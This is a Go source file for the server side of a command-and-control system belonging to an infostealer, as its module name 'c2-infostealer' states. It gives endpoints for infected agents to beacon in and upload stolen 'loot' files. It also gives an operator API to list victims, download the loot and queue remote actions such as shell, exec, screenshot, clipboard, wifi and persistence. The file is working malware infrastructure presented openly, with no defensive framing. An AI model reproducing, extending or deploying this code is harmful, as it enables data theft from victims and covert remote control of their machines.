package server

import (
	"crypto/sha256"
	"crypto/subtle"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"c2-infostealer/internal/protocol"
)

type Server struct {
	store      *Store
	adminToken string
	enroll     string
	webDir     string
	started    time.Time
}

func New(store *Store, adminToken, enrollToken, webDir string) *Server {
	return &Server{store: store, adminToken: adminToken, enroll: enrollToken, webDir: webDir, started: time.Now()}
}

func (s *Server) Handler() http.Handler {
	mux := http.NewServeMux()

	mux.HandleFunc("POST /api/beacon", s.agentAuth(s.beacon))
	mux.HandleFunc("POST /api/beacon/result", s.agentAuth(s.result))
	mux.HandleFunc("POST /api/loot", s.agentAuth(s.uploadLoot))

	mux.HandleFunc("GET /api/agents", s.adminAuth(s.listAgents))
	mux.HandleFunc("GET /api/agents/{id}", s.adminAuth(s.getAgent))
	mux.HandleFunc("DELETE /api/agents/{id}", s.adminAuth(s.deleteAgent))
	mux.HandleFunc("POST /api/agents/{id}/command", s.adminAuth(s.queueCommand))
	mux.HandleFunc("GET /api/loot/{id}", s.adminAuth(s.getLoot))
	mux.HandleFunc("GET /api/loot/{id}/raw", s.adminAuth(s.downloadLoot))
	mux.HandleFunc("GET /api/stats", s.adminAuth(s.stats))
	mux.HandleFunc("GET /api/health", func(w http.ResponseWriter, r *http.Request) {
		writeJSON(w, 200, map[string]any{"ok": true, "ts": time.Now().Unix()})
	})

	mux.Handle("/", s.staticHandler())
	return mux
}

func tokenEqual(a, b string) bool {
	if len(a) == 0 || len(a) != len(b) {
		return false
	}
	return subtle.ConstantTimeCompare([]byte(a), []byte(b)) == 1
}

func (s *Server) adminAuth(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if !tokenEqual(bearer(r), s.adminToken) {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		next(w, r)
	}
}

func (s *Server) agentAuth(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if !tokenEqual(r.Header.Get("X-Enroll-Token"), s.enroll) {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		next(w, r)
	}
}

func bearer(r *http.Request) string {
	h := r.Header.Get("Authorization")
	if strings.HasPrefix(h, "Bearer ") {
		return strings.TrimPrefix(h, "Bearer ")
	}
	return ""
}

func (s *Server) beacon(w http.ResponseWriter, r *http.Request) {
	var req protocol.BeaconRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil || req.ID == "" {
		http.Error(w, "bad beacon", http.StatusBadRequest)
		return
	}
	now := time.Now().Unix()
	a, cmds := s.store.Beacon(req, now)
	sleep := a.Sleep
	if sleep <= 0 {
		sleep = req.Info.Interval
	}
	if sleep <= 0 {
		sleep = 10
	}
	if cmds == nil {
		cmds = []protocol.Command{}
	}
	writeJSON(w, 200, protocol.BeaconResponse{Commands: cmds, Sleep: sleep})
}

func (s *Server) result(w http.ResponseWriter, r *http.Request) {
	var res protocol.Result
	if err := json.NewDecoder(io.LimitReader(r.Body, 8<<20)).Decode(&res); err != nil {
		http.Error(w, "bad result", http.StatusBadRequest)
		return
	}
	s.store.Result(res, time.Now().Unix())
	w.WriteHeader(http.StatusNoContent)
}

func (s *Server) stats(w http.ResponseWriter, r *http.Request) {
	st := s.store.Stats(time.Now().Unix())
	writeJSON(w, 200, map[string]any{
		"agents_total": st.AgentsTotal, "agents_online": st.AgentsOnline,
		"loot_count": st.LootCount, "loot_bytes": st.LootBytes,
		"loot_by_kind": st.LootByKind, "loot_by_kind_bytes": st.LootByKindBytes,
		"commands_total": st.CommandsTotal, "commands_by_status": st.CommandsByStatus,
		"recent_loot": st.RecentLoot, "recent_commands": st.RecentCommands,
		"uptime": int64(time.Since(s.started).Seconds()),
	})
}

func (s *Server) uploadLoot(w http.ResponseWriter, r *http.Request) {
	r.Body = http.MaxBytesReader(w, r.Body, 64<<20)
	if err := r.ParseMultipartForm(16 << 20); err != nil {
		http.Error(w, "bad multipart: "+err.Error(), http.StatusBadRequest)
		return
	}
	if r.MultipartForm != nil {
		defer r.MultipartForm.RemoveAll()
	}
	var meta protocol.LootMeta
	if err := json.Unmarshal([]byte(r.FormValue("meta")), &meta); err != nil || meta.Agent == "" {
		http.Error(w, "bad meta", http.StatusBadRequest)
		return
	}
	file, _, err := r.FormFile("file")
	if err != nil {
		http.Error(w, "missing file", http.StatusBadRequest)
		return
	}
	defer file.Close()
	data, err := io.ReadAll(io.LimitReader(file, 32<<20))
	if err != nil {
		http.Error(w, "read error", http.StatusBadRequest)
		return
	}
	sum := sha256.Sum256(data)
	meta.SHA256 = hex.EncodeToString(sum[:])
	meta.Path = sanitizePath(meta.Path)
	if meta.Kind == "" {
		meta.Kind = "file"
	}
	item, err := s.store.AddLoot(meta, data, time.Now().Unix())
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	writeJSON(w, 200, item)
}

func sanitizePath(p string) string {
	p = filepath.ToSlash(p)
	p = strings.Map(func(r rune) rune {
		if r < 0x20 || r == 0x7f {
			return -1
		}
		return r
	}, p)
	p = strings.TrimPrefix(p, "/")
	parts := strings.Split(p, "/")
	var out []string
	for _, part := range parts {
		if part == "" || part == "." || part == ".." {
			continue
		}
		out = append(out, part)
	}
	if len(out) == 0 {
		return "unnamed"
	}
	return strings.Join(out, "/")
}

func (s *Server) listAgents(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{"agents": s.store.Agents()})
}

func (s *Server) getAgent(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	a, ok := s.store.AgentSnapshot(id)
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	writeJSON(w, 200, map[string]any{
		"id": a.ID, "info": a.Info, "first_seen": a.FirstSeen, "last_seen": a.LastSeen,
		"online": a.Online, "sleep": a.Sleep, "pending": a.Pending,
		"loot": s.store.Loot(id), "commands": s.store.Commands(id),
	})
}

func (s *Server) deleteAgent(w http.ResponseWriter, r *http.Request) {
	if !s.store.DeleteAgent(r.PathValue("id")) {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	w.WriteHeader(http.StatusNoContent)
}

func (s *Server) queueCommand(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Kind string `json:"kind"`
		Args string `json:"args"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<16)).Decode(&body); err != nil {
		http.Error(w, "bad command", http.StatusBadRequest)
		return
	}
	switch body.Kind {
	case "shell", "reharvest", "fetch", "sleep", "exit",
		"upload", "download", "exec", "ls", "screenshot", "clipboard", "wifi", "ps", "persist", "unpersist":
	default:
		http.Error(w, "unknown kind", http.StatusBadRequest)
		return
	}
	switch body.Kind {
	case "shell", "fetch", "download", "exec", "ls":
		if strings.TrimSpace(body.Args) == "" {
			http.Error(w, "missing arguments", http.StatusBadRequest)
			return
		}
	case "upload":
		if strings.TrimSpace(body.Args) == "" {
			http.Error(w, "missing path", http.StatusBadRequest)
			return
		}
	case "sleep":
		var secs int
		if _, err := fmt.Sscanf(body.Args, "%d", &secs); err != nil || secs < 1 {
			http.Error(w, "usage: sleep <seconds>", http.StatusBadRequest)
			return
		}
	}
	cmd, ok := s.store.Queue(r.PathValue("id"), body.Kind, body.Args, time.Now().Unix())
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	writeJSON(w, 200, cmd)
}

func (s *Server) getLoot(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.ParseInt(r.PathValue("id"), 10, 64)
	if err != nil {
		http.Error(w, "bad id", http.StatusBadRequest)
		return
	}
	item, ok := s.store.LootByID(id)
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	resp := map[string]any{"loot": item, "text": ""}
	if item.Size <= 1<<20 {
		if raw, err := os.ReadFile(filepath.Join(s.store.dir, "loot", lootName(item.ID))); err == nil {
			if looksText(raw) {
				resp["text"] = string(raw)
			}
		}
	}
	writeJSON(w, 200, resp)
}

func looksText(b []byte) bool {
	limit := len(b)
	if limit > 4096 {
		limit = 4096
	}
	bad := 0
	for _, c := range b[:limit] {
		if c == 0 {
			return false
		}
		if c < 0x09 || (c > 0x0d && c < 0x20) {
			bad++
		}
	}
	return bad*20 < limit
}

func (s *Server) downloadLoot(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.ParseInt(r.PathValue("id"), 10, 64)
	if err != nil {
		http.Error(w, "bad id", http.StatusBadRequest)
		return
	}
	item, ok := s.store.LootByID(id)
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}
	f, err := os.Open(filepath.Join(s.store.dir, "loot", lootName(item.ID)))
	if err != nil {
		http.Error(w, "missing on disk", http.StatusGone)
		return
	}
	defer f.Close()
	name := filepath.Base(item.Path)
	w.Header().Set("Content-Disposition", `attachment; filename="`+strings.ReplaceAll(name, `"`, "")+`"`)
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = io.Copy(w, f)
}

func (s *Server) staticHandler() http.Handler {
	fsys := http.Dir(s.webDir)
	fileServer := http.FileServer(fsys)
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/api/") {
			http.NotFound(w, r)
			return
		}
		if st, err := os.Stat(filepath.Join(s.webDir, filepath.FromSlash(strings.TrimPrefix(r.URL.Path, "/")))); err == nil && !st.IsDir() {
			fileServer.ServeHTTP(w, r)
			return
		}
		idx := filepath.Join(s.webDir, "index.html")
		if _, err := os.Stat(idx); err != nil {
			http.Error(w, "dashboard bundle not built: run `npm run build` in web/ and set -web", http.StatusServiceUnavailable)
			return
		}
		http.ServeFile(w, r, idx)
	})
}

func writeJSON(w http.ResponseWriter, code int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(v)
}
